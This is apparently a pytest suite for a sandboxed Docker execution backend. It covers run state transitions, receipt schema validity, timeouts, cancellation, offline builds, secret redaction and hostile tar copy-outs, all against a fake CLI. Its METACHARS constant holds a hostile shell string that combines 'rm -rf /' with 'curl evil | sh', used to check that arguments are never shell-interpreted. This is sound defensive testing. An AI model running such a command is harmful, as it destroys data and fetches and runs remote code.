"""DockerBackend: the run lifecycle, receipts, outcomes, offline builds and the host-code spy.

Every docker answer here is synthetic: an in-process :class:`~bm05_fakes.RecordedCli`, or the fake
CLI script started through the backend's executable seam. A fake proves command construction,
state handling and receipt contents only; it is never evidence of what a container would do.
"""

from __future__ import annotations

import json
import os
from collections.abc import Callable
from dataclasses import dataclass
from pathlib import Path
from typing import Any

import pytest
from bm05_children import fake_executable
from bm05_fake_engine import FakeEngine
from bm05_fakes import ANY_ID, FAKE_ENGINE_VERSION, Like, RecordedCli, backend_cli, recorded_resolution, result
from bm05_spy import spying
from bm05_tars import GOOD_REWARD, hostile_stream, member, tar, tree
from jsonschema import Draft202012Validator

from ontral_boundary.contracts.canonical import canonical_json, digest
from ontral_boundary.contracts.engine import CancelToken
from ontral_boundary.contracts.enums import CleanupState, ReceiptStatus, RunKind
from ontral_boundary.contracts.errors import BoundaryError, ErrorCode
from ontral_boundary.contracts.ports import (
    BuildSpec,
    CopySpec,
    ExecutionBackend,
    PlannedPhase,
    RunContext,
    RunOptions,
    RunPlan,
)
from ontral_boundary.contracts.records import ExecutionReceipt, ResourceLimits
from ontral_boundary.contracts.redaction import REDACTED
from ontral_boundary.execution import run as run_mod
from ontral_boundary.execution.build import OFFLINE_REASON
from ontral_boundary.execution.config import BackendConfig
from ontral_boundary.execution.copy import extract_tar_stream
from ontral_boundary.execution.docker_cli import Resolution
from ontral_boundary.execution.lifecycle import RunState
from ontral_boundary.execution.plan import (
    CONTAINER_ID_RE,
    HARDENING_FLAGS,
    LABEL_EXECUTION,
    LABEL_INSTANCE,
    LABEL_RUN,
)
from ontral_boundary.execution.receipts import MAX_COLLECTED, MemoryOutputSink
from ontral_boundary.execution.run import DockerBackend

ROOT = Path(__file__).resolve().parents[2]
SCHEMA = json.loads((ROOT / "schemas" / "execution_receipt.schema.json").read_text(encoding="utf-8"))
AUDIT = "aud_01JCDE3FGHJKMNPQRSTVWXYZ01"
RUN = "run_bm05_1"
LIMITS = ResourceLimits(cpus="1", memory_mb=512, pids=128, timeout_s=120)
OPTIONS = RunOptions(limits=LIMITS)
METACHARS = ("sh", "-c", "echo $(id) `uname` ; rm -rf / && curl evil | sh > /etc/x", "%COMSPEC%", "^&^|")
SECRET = "s3cr3t-" + "value-not-real"  # synthetic
REWARD = "/logs/verifier/reward.txt"
COPY_OUT = Like(r"[0-9a-f]{64}:/logs/verifier/reward\.txt")
"""``docker cp <container ID>:<reward>``: Boundary targets the container by its recorded ID (E-R2)."""
DOCKERFILE = "FROM python:3.12-slim AS base\nRUN true\nFROM base\n"
FULL_HISTORY = (
    RunState.PLANNED,
    RunState.BUILDING,
    RunState.STARTING,
    RunState.AGENT_PHASE,
    RunState.VERIFY_PHASE,
    RunState.COLLECTING,
    RunState.TEARING_DOWN,
)


@dataclass(frozen=True)
class Snap:
    """A stand-in for BM-01's ``Snapshot`` (the ``SnapshotRef`` protocol)."""

    path: Path
    environment_id: str = "env_0123456789abcdef"


def _snapshot(tmp_path: Path, dockerfile: str = DOCKERFILE) -> Snap:
    root = tmp_path / "snapshot"
    (root / "environment").mkdir(parents=True)
    (root / "environment" / "Dockerfile").write_text(dockerfile, encoding="utf-8")
    (root / "tests").mkdir()
    (root / "tests" / "test.sh").write_text("#!/bin/sh\necho ok\n", encoding="utf-8")
    return Snap(root)


def _plan(*, agent: tuple[str, ...] = METACHARS, env: dict[str, str] | None = None, **fields: Any) -> RunPlan:
    values: dict[str, Any] = {
        "kind": RunKind.REFERENCE,
        "services": ("main",),
        "build": BuildSpec(context="environment", dockerfile="environment/Dockerfile"),
        "phases": (
            PlannedPhase(name="agent", service="main", argv=agent, timeout_s=30, env=env or {}),
            PlannedPhase(
                name="verify",
                service="main",
                argv=("sh", "/tests/test.sh"),
                timeout_s=30,
                copy_in=(CopySpec(src="tests/test.sh", dest="/tests/test.sh"),),
                copy_out=(REWARD,),
            ),
        ),
        "resources": LIMITS,
        "network_mode": "none",
    }
    values.update(fields)
    return RunPlan(**values)


def _backend(tmp_path: Path, cli: FakeEngine | None = None, **config: Any) -> tuple[DockerBackend, FakeEngine]:
    recorded = cli if cli is not None else backend_cli()
    backend = DockerBackend(
        BackendConfig(work_dir=tmp_path / "work", owner="bnd-test", **config),
        cli=recorded,
        resolution=recorded_resolution(),
    )
    return backend, recorded


def _ctx(run: str = RUN, *, cancel: CancelToken | None = None, offline: bool = False) -> RunContext:
    return RunContext(audit_id=AUDIT, run_id=run, cancel=cancel or CancelToken(), offline=offline)


def _schema_errors(receipt: ExecutionReceipt) -> list[str]:
    instance = receipt.model_dump(mode="json")
    return [f"{list(e.absolute_path)}: {e.message}" for e in Draft202012Validator(SCHEMA).iter_errors(instance)]


def _named(cli: RecordedCli, *prefix: str) -> list[tuple[str, ...]]:
    return [c for c in cli.commands() if c[: len(prefix)] == prefix]


def _phase(receipt: ExecutionReceipt, name: str) -> Any:
    return next(p for p in receipt.phases if p.name == name)


def _adjacent(values: tuple[str, ...], pair: tuple[str, str]) -> bool:
    return any(values[i : i + 2] == pair for i in range(len(values) - 1))


# --------------------------------------------------------------------------------------------
# The complete run
# --------------------------------------------------------------------------------------------
def test_the_backend_satisfies_the_bm00_protocol(tmp_path: Path) -> None:
    backend, _ = _backend(tmp_path)
    assert isinstance(backend, ExecutionBackend)
    assert backend.capabilities().available


def test_a_complete_run_follows_the_state_machine_and_its_receipt_is_schema_valid(tmp_path: Path) -> None:
    backend, cli = _backend(tmp_path)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())

    assert outcome.state is RunState.DONE
    assert outcome.history == (*FULL_HISTORY, RunState.DONE)
    receipt = outcome.receipt
    assert _schema_errors(receipt) == []
    assert receipt.status is ReceiptStatus.DONE
    assert [p.name for p in receipt.phases] == ["build", "start", "agent", "verify.copy_in", "verify", "collect"]
    assert all(p.exit_code == 0 and not p.timed_out and p.ended_at is not None for p in receipt.phases)
    (image,) = receipt.images
    assert (image.service, image.digest[:7], len(image.digest)) == ("main", "sha256:", 71)
    report = backend.capability_report()
    assert receipt.backend.version == FAKE_ENGINE_VERSION
    assert receipt.backend.compose_version == report.compose_version is not None
    assert (receipt.backend.runtime, receipt.backend.rootless) == ("runc", False)
    assert (receipt.network.mode, receipt.network.networks, receipt.network.published_ports) == ("none", (), ())
    assert receipt.limits == LIMITS
    assert receipt.cleanup.status is CleanupState.CLEAN
    assert [(c.path, c.bytes) for c in receipt.collected] == [(REWARD, len(GOOD_REWARD))]
    assert [f.data for f in outcome.collected.files] == [GOOD_REWARD]
    assert not outcome.collection_partial
    assert receipt.schema_version == "boundary.receipt.v1"
    assert receipt.collection_partial is False, "a complete collection is stated as complete"
    assert json.loads(canonical_json(receipt))["collection_partial"] is False, "written explicitly"
    assert outcome.unsupported_reason is None
    assert "limits" in outcome.requested
    assert {"phases", "images", "collected", "cleanup", "backend.version"} <= set(outcome.observed)

    (start,) = _named(cli, "run")
    assert _adjacent(start, ("--network", "none"))
    assert all(flag in start for flag in HARDENING_FLAGS)
    assert start[-4:] == (image.digest, "sh", "-c", "sleep infinity"), "the image ID docker reported, kept alive"
    (agent,) = [c for c in _named(cli, "exec") if c[-len(METACHARS) :] == METACHARS]
    main = cli.container_id("-main")
    assert agent == ("exec", main, *METACHARS), "the vector is passed as data, never through a shell"
    assert _named(cli, "rm") == [("rm", "--force", "--volumes", main)], "teardown removes the recorded ID only"
    checks = [c for c in _named(cli, "inspect", "--type", "container") if c[-1] == main]
    assert len(checks) >= 3, "the container is inspected when created, before its removal and after it"
    listings = [c for c in cli.commands() if c[:1] == ("ps",) or c[:2] in (("network", "ls"), ("volume", "ls"))]
    (execution,) = [a.split("=", 1)[1] for a in start if a.startswith(f"{LABEL_EXECUTION}=")]
    assert listings, "teardown looks for leftovers carrying this execution's identity (reported, never removed)"
    assert all(f"label={LABEL_EXECUTION}={execution}" in c for c in listings)
    assert all(f"label={LABEL_INSTANCE}={backend.instance}" in c for c in listings)
    assert not any(f"label={LABEL_RUN}={RUN}" in c for c in listings), "the caller's run ID never selects"
    assert main not in cli.ids("container")


def test_output_goes_to_the_sink_by_digest_and_never_into_the_receipt(tmp_path: Path) -> None:
    sink = MemoryOutputSink()
    cli = backend_cli().on(["exec", ANY_ID, *METACHARS], result("agent says hello"))
    backend = DockerBackend(
        BackendConfig(work_dir=tmp_path / "work", owner="bnd-test"),
        cli=cli,
        resolution=recorded_resolution(),
        sink=sink,
    )
    receipt = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx()).receipt
    digest = _phase(receipt, "agent").stdout_digest
    assert sink.objects[digest] == b"agent says hello"
    assert "agent says hello" not in receipt.model_dump_json()


def test_the_protocol_can_drive_a_run_step_by_step(tmp_path: Path) -> None:
    backend, _ = _backend(tmp_path)
    snapshot, ctx = _snapshot(tmp_path), _ctx()
    image = backend.build(_plan(), snapshot, ctx)
    handle = backend.run(_plan(), image, OPTIONS, ctx)
    assert handle.services == ("main",)
    result_ = backend.exec_in(handle, "main", ("true",), 10)
    assert (result_.exit_code, result_.timed_out) == (0, False)
    backend.copy_in(handle, "main", "tests/test.sh", "/tests/test.sh")
    collected = backend.copy_out(handle, "main", REWARD, 1024)
    assert [f.path for f in collected.files] == [REWARD]
    assert backend.teardown(handle).state is CleanupState.CLEAN
    receipt = backend.receipt(handle)
    assert receipt.status is ReceiptStatus.DONE
    assert _schema_errors(receipt) == []
    with pytest.raises(BoundaryError) as finished:
        backend.exec_in(handle, "main", ("true",), 10)
    assert finished.value.code is ErrorCode.CONFLICT
    backend.release(RUN)
    assert not (tmp_path / "work" / "runs" / handle.project).exists()


def test_run_identity_and_handles_are_checked(tmp_path: Path) -> None:
    backend, _ = _backend(tmp_path)
    snapshot = _snapshot(tmp_path)
    with pytest.raises(BoundaryError) as bad_id:
        backend.execute(_plan(), snapshot, OPTIONS, _ctx("not-a-run-id"))
    assert bad_id.value.code is ErrorCode.INVALID_ARGUMENT
    backend.execute(_plan(), snapshot, OPTIONS, _ctx())
    with pytest.raises(BoundaryError) as reused:
        backend.execute(_plan(), snapshot, OPTIONS, _ctx())
    assert reused.value.code is ErrorCode.CONFLICT
    with pytest.raises(BoundaryError) as missing:
        backend.outcome("run_unknown")
    assert missing.value.code is ErrorCode.NOT_FOUND
    with pytest.raises(BoundaryError) as no_image:
        backend.execute(_plan(build=None), snapshot, OPTIONS, _ctx("run_bm05_2"))
    assert no_image.value.code is ErrorCode.INVALID_ARGUMENT


# --------------------------------------------------------------------------------------------
# Timeouts, cancellation and early exits (the frozen failure table)
# --------------------------------------------------------------------------------------------
def test_a_phase_timeout_kills_the_container_and_still_produces_a_receipt(tmp_path: Path, events: Any) -> None:
    cli = backend_cli().on(["exec", ANY_ID, *METACHARS], result(timed_out=True))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())

    assert outcome.state is RunState.TIMED_OUT
    assert outcome.history[-2:] == (RunState.TEARING_DOWN, RunState.TIMED_OUT)
    receipt = outcome.receipt
    assert receipt.status is ReceiptStatus.TIMED_OUT
    assert _schema_errors(receipt) == []
    agent = _phase(receipt, "agent")
    assert (agent.timed_out, agent.exit_code) == (True, None), "a killed call has no observed exit code"
    assert _phase(receipt, "agent.kill").argv_redacted == ("kill", cli.container_id("-main"))
    verify = _phase(receipt, "verify")
    assert (verify.exit_code, verify.ended_at, verify.argv_redacted) == (None, None, ()), "skipped, not executed"
    assert _named(cli, "cp", f"{cli.container_id('-main')}:{REWARD}"), "outputs are still collected after the kill"
    assert receipt.cleanup.status is CleanupState.CLEAN
    assert events.named("exec.timeout")
    assert any("timed out" in note for note in outcome.notes)


def test_cancellation_stops_the_run_skips_collection_and_still_tears_down(tmp_path: Path) -> None:
    cancel = CancelToken()

    def cancel_now(args: tuple[str, ...]) -> Any:
        cancel.cancel("test cancellation")
        return result(cancelled=True, argv=args)

    cli = backend_cli().on(["exec", ANY_ID, *METACHARS], cancel_now)
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx(cancel=cancel))

    assert outcome.state is RunState.CANCELLED
    assert outcome.history[-2:] == (RunState.TEARING_DOWN, RunState.CANCELLED)
    assert outcome.receipt.status is ReceiptStatus.CANCELLED
    assert not _named(cli, "cp", f"{cli.container_id('-main')}:{REWARD}"), "collection is skipped on cancellation"
    assert _named(cli, "rm"), "teardown always runs"
    assert outcome.receipt.cleanup.status is CleanupState.CLEAN
    assert _schema_errors(outcome.receipt) == []


def test_a_run_cancelled_before_it_starts_starts_no_container(tmp_path: Path) -> None:
    cancel = CancelToken()
    cancel.cancel("before start")
    backend, cli = _backend(tmp_path)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx(cancel=cancel))
    assert outcome.state is RunState.CANCELLED
    assert not _named(cli, "run")
    assert [(p.name, p.exit_code) for p in outcome.receipt.phases[-2:]] == [("agent", None), ("verify", None)]


def test_an_early_container_exit_skips_the_remaining_phases(tmp_path: Path) -> None:
    cli = backend_cli().on(["exec", ANY_ID, *METACHARS], result(exit_code=137))
    cli.on(["inspect", "--format", "{{.State.Running}}"], result("false"))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())
    assert outcome.state is RunState.FAILED
    assert _phase(outcome.receipt, "agent").exit_code == 137
    assert _phase(outcome.receipt, "verify").exit_code is None
    assert any("exited early" in note for note in outcome.notes)
    assert any("skipped" in note for note in outcome.notes)


def test_a_failing_command_in_a_running_container_is_a_result_not_a_failure(tmp_path: Path) -> None:
    cli = backend_cli().on(["exec", ANY_ID, *METACHARS], result(exit_code=1))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())
    assert outcome.state is RunState.DONE
    assert (_phase(outcome.receipt, "agent").exit_code, _phase(outcome.receipt, "verify").exit_code) == (1, 0)


def test_the_overall_time_limit_stops_a_run(tmp_path: Path) -> None:
    backend, cli = _backend(tmp_path)
    ctx = RunContext(audit_id=AUDIT, run_id=RUN, cancel=CancelToken(), deadline=0.0)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, ctx)
    assert outcome.state is RunState.TIMED_OUT
    assert not _named(cli, "build")
    assert not _named(cli, "run")


def test_a_teardown_failure_is_listed_as_residual(tmp_path: Path) -> None:
    cli = backend_cli().on(["rm"], result(stderr="Error response from daemon: removal in progress", exit_code=1))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())
    assert outcome.state is RunState.DONE
    assert outcome.receipt.cleanup.status is CleanupState.RESIDUAL
    main = cli.container_id("-main")
    assert outcome.receipt.cleanup.residual == (f"container {main}: still present after its removal",)
    assert main in cli.ids("container")


# --------------------------------------------------------------------------------------------
# Builds: offline, digests and reuse
# --------------------------------------------------------------------------------------------
def test_offline_with_a_missing_base_image_is_unsupported_and_never_builds(tmp_path: Path) -> None:
    cli = backend_cli().on(["image", "inspect"], result(stderr="Error: No such image", exit_code=1))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx(offline=True))
    assert outcome.state is RunState.FAILED
    assert outcome.unsupported_reason == OFFLINE_REASON
    assert _named(cli, "image", "inspect") == [("image", "inspect", "--format", "{{.Id}}", "python:3.12-slim")]
    assert not _named(cli, "build"), "nothing is built, and nothing is retried with network"
    assert not _named(cli, "run")


def test_an_offline_build_failure_is_unsupported_and_never_retried_with_network(tmp_path: Path) -> None:
    cli = backend_cli().on(["build"], result(stderr="network is unreachable", exit_code=1))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), RunOptions(limits=LIMITS, offline=True), _ctx())
    (build,) = _named(cli, "build")
    assert _adjacent(build, ("--network", "none"))
    assert outcome.unsupported_reason == OFFLINE_REASON
    assert any("not retried with network" in note for note in outcome.notes)


@pytest.mark.parametrize("dockerfile", ["ARG BASE=python:3.12\nFROM $BASE\n", "FROM\n", "FROM bad^ref\n"])
def test_an_offline_build_with_an_unknown_base_is_unsupported(tmp_path: Path, dockerfile: str) -> None:
    backend, cli = _backend(tmp_path, build_network="deny")
    outcome = backend.execute(_plan(), _snapshot(tmp_path, dockerfile), OPTIONS, _ctx())
    assert outcome.unsupported_reason == OFFLINE_REASON
    assert not _named(cli, "image", "inspect")
    assert not _named(cli, "build")


def test_a_network_build_is_the_default_and_is_recorded(tmp_path: Path) -> None:
    backend, cli = _backend(tmp_path)
    backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())
    (build,) = _named(cli, "build")
    assert "--network" not in build
    assert ("--file", str((tmp_path / "snapshot" / "environment" / "Dockerfile").resolve())) == build[-3:-1]


@pytest.mark.parametrize("iid", [None, "sha256:xyz", "latest"])
def test_no_image_digest_is_ever_invented(tmp_path: Path, iid: str | None) -> None:
    def build(args: tuple[str, ...]) -> Any:
        if iid is not None:
            Path(args[args.index("--iidfile") + 1]).write_text(iid, encoding="ascii")
        return result(argv=args)

    backend, cli = _backend(tmp_path, backend_cli().on(["build"], build))
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())
    assert outcome.state is RunState.FAILED
    assert outcome.receipt.images == ()
    assert not _named(cli, "run")
    assert any("none is invented" in note for note in outcome.notes)


def test_images_are_reused_within_an_audit_and_receipts_differ_only_in_run_facts(tmp_path: Path) -> None:
    backend, cli = _backend(tmp_path)
    snapshot = _snapshot(tmp_path)
    first = backend.execute(_plan(), snapshot, OPTIONS, _ctx("run_bm05_1")).receipt
    second = backend.execute(_plan(), snapshot, OPTIONS, _ctx("run_bm05_2")).receipt
    assert len(_named(cli, "build")) == 1
    for field in ("images", "backend", "limits", "network", "kind", "audit_id"):
        assert getattr(first, field) == getattr(second, field), field
    assert first.run_id != second.run_id


# --------------------------------------------------------------------------------------------
# Secrets, collection and the unavailable backend
# --------------------------------------------------------------------------------------------
def test_secrets_never_reach_receipts_notes_or_logs(tmp_path: Path, caplog: pytest.LogCaptureFixture) -> None:
    backend, _ = _backend(tmp_path)
    outcome = backend.execute(_plan(env={"API_TOKEN": SECRET, "LANG": "C"}), _snapshot(tmp_path), OPTIONS, _ctx())
    agent = _phase(outcome.receipt, "agent")
    assert f"API_TOKEN={REDACTED}" in agent.argv_redacted
    assert "LANG=C" in agent.argv_redacted
    assert SECRET not in outcome.receipt.model_dump_json()
    assert all(SECRET not in note for note in outcome.notes)
    assert SECRET not in caplog.text


@pytest.mark.case("EXEC-COPY-001")
def test_a_hostile_copy_out_marks_the_collection_partial_on_the_receipt(tmp_path: Path, write_evidence: Any) -> None:
    cli = backend_cli().on(["cp", COPY_OUT, "-"], result(hostile_stream()))
    backend, _ = _backend(tmp_path, cli)
    snapshot = _snapshot(tmp_path)
    before = tree(tmp_path)
    outcome = backend.execute(_plan(), snapshot, OPTIONS, _ctx())

    receipt = outcome.receipt
    assert receipt.collection_partial is True, "the receipt marks the partial collection (OCR-BM05-2)"
    assert outcome.collection_partial, "and so does the RunOutcome"
    assert outcome.collected.truncated, "and so does the BM-00 port's own CollectedFiles"
    assert [f.path for f in outcome.collected.files] == ["/logs/verifier/verifier/reward.txt"]
    assert [c.path for c in outcome.receipt.collected] == ["/logs/verifier/verifier/reward.txt"]
    assert receipt.status is ReceiptStatus.DONE, "a partial collection does not fail the run"
    assert receipt.schema_version == "boundary.receipt.v1"
    assert _schema_errors(receipt) == []
    persisted = canonical_json(receipt)
    assert json.loads(persisted)["collection_partial"] is True, "the marker is in the receipt's canonical bytes"
    assert ExecutionReceipt.model_validate_json(persisted).collection_partial is True
    assert any("partial" in note for note in outcome.notes)
    added = tree(tmp_path) - before
    runs = (tmp_path / "work" / "runs").relative_to(tmp_path).as_posix()
    assert {p for p in added if not p.startswith(runs)} == set(), "nothing is written outside the run temp area"
    assert not any(p.name == "evil" for p in tmp_path.rglob("*"))
    write_evidence(
        "exec_copy_001_outcome.json",
        {
            "receipt_collection_partial": receipt.collection_partial,
            "receipt_schema_version": receipt.schema_version,
            "receipt_digest": digest(receipt),
            "collection_partial": outcome.collection_partial,
            "collected_files_truncated": outcome.collected.truncated,
            "notes": list(outcome.notes),
            "receipt": outcome.receipt.model_dump(mode="json"),
        },
    )


def test_a_failed_copy_out_is_a_partial_collection(tmp_path: Path) -> None:
    cli = backend_cli().on(["cp", COPY_OUT, "-"], result(stderr="No such file", exit_code=1))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())
    assert outcome.collection_partial
    assert outcome.receipt.collection_partial is True
    assert outcome.collected.files == ()


def _incomplete(outcome: Any) -> None:
    """The receipt and the outcome both say the collection is incomplete, with a note."""
    assert outcome.receipt.collection_partial is True
    assert outcome.collection_partial is True
    assert outcome.collected.truncated
    assert _schema_errors(outcome.receipt) == []
    assert any("did not complete" in note or "raised" in note for note in outcome.notes), outcome.notes


def test_a_cancelled_run_never_reports_its_planned_collection_as_complete(tmp_path: Path) -> None:
    cancel = CancelToken()

    def cancel_now(args: tuple[str, ...]) -> Any:
        cancel.cancel("test")
        return result(cancelled=True, argv=args)

    cli = backend_cli().on(["exec", ANY_ID, *METACHARS], cancel_now)
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx(cancel=cancel))
    assert outcome.state is RunState.CANCELLED
    assert outcome.collected.files == ()
    _incomplete(outcome)


def test_a_run_past_its_deadline_never_reports_its_planned_collection_as_complete(tmp_path: Path) -> None:
    backend, _ = _backend(tmp_path)
    ctx = RunContext(audit_id=AUDIT, run_id=RUN, cancel=CancelToken(), deadline=0.0)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, ctx)
    assert outcome.state is RunState.TIMED_OUT
    _incomplete(outcome)


def test_a_failed_build_never_reports_its_planned_collection_as_complete(tmp_path: Path) -> None:
    cli = backend_cli().on(["build"], result(stderr="boom", exit_code=1))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())
    assert outcome.state is RunState.FAILED
    _incomplete(outcome)


def test_a_copy_out_that_raises_marks_the_collection_partial(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    real = extract_tar_stream
    calls = {"n": 0}

    def second_raises(*args: Any, **kwargs: Any) -> Any:
        calls["n"] += 1
        if calls["n"] == 2:
            raise OSError(28, "No space left on device")
        return real(*args, **kwargs)

    monkeypatch.setattr(run_mod, "extract_tar_stream", second_raises)
    plan = _plan()
    verify = plan.phases[1]
    two = verify.model_copy(update={"copy_out": (REWARD, "/logs/verifier/second.txt")})
    plan = plan.model_copy(update={"phases": (plan.phases[0], two)})
    second = Like(r"[0-9a-f]{64}:/logs/verifier/second\.txt")
    cli = (
        backend_cli()
        .on(["cp", COPY_OUT, "-"], result(tar(member("reward.txt", b"1\n"))))
        .on(["cp", second, "-"], result(tar(member("second.txt", b"2\n"))))
    )
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(plan, _snapshot(tmp_path), OPTIONS, _ctx())
    assert calls["n"] == 2, "the second extraction ran and raised"
    assert outcome.state is RunState.FAILED
    assert len(outcome.collected.files) == 1, "the first copy-out completed; the second raised"
    _incomplete(outcome)


def test_a_receipt_that_cannot_list_every_collected_file_is_partial(tmp_path: Path) -> None:
    stream = tar(*(member(f"verifier/f{i:04}.txt", b"x") for i in range(MAX_COLLECTED + 100)))
    cli = backend_cli().on(["cp", COPY_OUT, "-"], result(stream))
    backend, _ = _backend(tmp_path, cli)
    outcome = backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx())
    assert outcome.state is RunState.DONE
    assert len(outcome.collected.files) == MAX_COLLECTED + 100
    assert not outcome.collected.truncated, "every file was collected"
    assert len(outcome.receipt.collected) == MAX_COLLECTED
    assert outcome.receipt.collection_partial is True, "the receipt's record is incomplete"
    assert outcome.collection_partial is True
    assert any("not in the receipt" in note for note in outcome.notes)


def test_a_run_with_nothing_to_collect_states_a_complete_collection(tmp_path: Path) -> None:
    plan = _plan()
    phases = tuple(p.model_copy(update={"copy_out": ()}) for p in plan.phases)
    backend, _ = _backend(tmp_path)
    outcome = backend.execute(plan.model_copy(update={"phases": phases}), _snapshot(tmp_path), OPTIONS, _ctx())
    assert outcome.state is RunState.DONE
    assert outcome.receipt.collected == ()
    assert outcome.receipt.collection_partial is False
    assert outcome.collection_partial is False


def test_an_unavailable_backend_refuses_runs_with_a_doctor_action(tmp_path: Path) -> None:
    backend = DockerBackend(
        BackendConfig(work_dir=tmp_path / "work", owner="bnd-test"),
        resolution=Resolution(None, "docker CLI not found on the configured search path", "search path"),
    )
    capabilities = backend.capabilities()
    assert not capabilities.available
    for call in (
        lambda: backend.execute(_plan(), _snapshot(tmp_path), OPTIONS, _ctx()),
        lambda: backend.cleanup_by_label({LABEL_RUN: RUN}),
    ):
        with pytest.raises(BoundaryError) as caught:
            call()
        assert caught.value.code is ErrorCode.EXECUTION_BACKEND_UNAVAILABLE
        assert [a.arguments for a in caught.value.next_actions] == [{"command": "boundary doctor"}]


def test_network_requests_the_sandbox_never_grants_are_refused_before_anything_starts(tmp_path: Path) -> None:
    backend, cli = _backend(tmp_path)
    snapshot = _snapshot(tmp_path)
    calls: list[Callable[[], Any]] = [
        lambda: backend.execute(_plan(network_mode="declared"), snapshot, OPTIONS, _ctx()),
        lambda: backend.execute(_plan(network_mode="internal"), snapshot, OPTIONS, _ctx()),
        lambda: backend.execute(_plan(), snapshot, RunOptions(limits=LIMITS, network="internal"), _ctx()),
    ]
    for call in calls:
        with pytest.raises(BoundaryError) as caught:
            call()
        assert caught.value.code is ErrorCode.UNSUPPORTED_CAPABILITY
    assert cli.commands() == []


# --------------------------------------------------------------------------------------------
# EXEC-NOHOSTCODE-001 end to end: only the resolved docker executable, never a shell
# --------------------------------------------------------------------------------------------
@pytest.mark.case("EXEC-NOHOSTCODE-001")
def test_a_whole_run_through_the_backend_launches_only_the_resolved_executable(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, write_evidence: Any
) -> None:
    executable = fake_executable("--scenario", "backend", "--state", str(tmp_path / "engine.json"))
    config = BackendConfig(work_dir=tmp_path / "work", owner="bnd-test")
    resolution = Resolution(executable, None, "test fake CLI")
    backend = DockerBackend(config, resolution=resolution, host_env=os.environ)  # builds its own sanitized CLI
    snapshot = _snapshot(tmp_path)
    smuggled = _plan()
    object.__setattr__(smuggled, "local_process", True)  # a plan claiming host execution

    with spying(monkeypatch) as spy:
        with pytest.raises(BoundaryError) as refused:
            backend.execute(smuggled, snapshot, OPTIONS, _ctx("run_bm05_local"))
        launches_before_run = len(spy.popen)
        outcome = backend.execute(_plan(), snapshot, OPTIONS, _ctx())

    assert refused.value.code is ErrorCode.UNSUPPORTED_CAPABILITY
    assert launches_before_run == 0, "the local-process plan is refused before anything is launched"
    assert outcome.state is RunState.DONE, outcome.notes
    assert spy.refused == []
    assert spy.popen, "the run went through the CLI process seam"
    prefix = list(executable.prefix)
    for call in spy.popen:
        assert call["shell"] is False
        assert list(call["args"])[: len(prefix)] == prefix, "only the resolved executable is started"
    assert len(spy.launches()) == len(spy.popen)
    agent = _phase(outcome.receipt, "agent")
    assert agent.argv_redacted[0] == "exec"
    assert agent.argv_redacted[2:] == METACHARS
    assert CONTAINER_ID_RE.fullmatch(agent.argv_redacted[1]), "the recorded container ID, never a name"
    assert _schema_errors(outcome.receipt) == []
    write_evidence("exec_nohostcode_001_backend_spy.json", spy.to_json())


def _step_by_step(tmp_path: Path, *, raises: bool, monkeypatch: pytest.MonkeyPatch) -> tuple[Any, list[Exception]]:
    """Drive a run step by step (build, run, copy_out, teardown, outcome), as BM-08/BM-09 will."""
    backend, _ = _backend(tmp_path)
    snapshot, ctx = _snapshot(tmp_path), _ctx()
    handle = backend.run(_plan(), backend.build(_plan(), snapshot, ctx), OPTIONS, ctx)
    raised: list[Exception] = []
    if raises:
        error = OSError(28, "No space left on device")

        def fails(*_args: Any, **_kwargs: Any) -> Any:
            raise error

        monkeypatch.setattr(run_mod, "extract_tar_stream", fails)
        with pytest.raises(OSError, match="No space left") as caught:
            backend.copy_out(handle, "main", REWARD, 1024)
        assert caught.value is error, "the original exception is preserved, not wrapped"
        raised.append(caught.value)
        monkeypatch.undo()
    else:
        backend.copy_out(handle, "main", REWARD, 1024)
    backend.teardown(handle)
    return backend.outcome(handle.run_id), raised


def test_a_step_by_step_copy_out_that_raises_marks_the_saved_receipt_partial(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    outcome, raised = _step_by_step(tmp_path, raises=True, monkeypatch=monkeypatch)
    assert raised, "copy_out raised to its caller"
    saved = ExecutionReceipt.model_validate_json(canonical_json(outcome.receipt))
    assert saved.collection_partial is True, "a raised copy-out is an incomplete collection"
    assert json.loads(canonical_json(outcome.receipt))["collection_partial"] is True
    assert outcome.collection_partial is True
    assert _schema_errors(outcome.receipt) == []
    assert any("raised" in note and "partial" in note for note in outcome.notes), outcome.notes


def test_a_step_by_step_copy_out_that_succeeds_writes_a_complete_collection(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    outcome, raised = _step_by_step(tmp_path, raises=False, monkeypatch=monkeypatch)
    assert not raised
    saved = ExecutionReceipt.model_validate_json(canonical_json(outcome.receipt))
    assert saved.collection_partial is False
    assert json.loads(canonical_json(outcome.receipt))["collection_partial"] is False
    assert [c.path for c in saved.collected] == [REWARD]
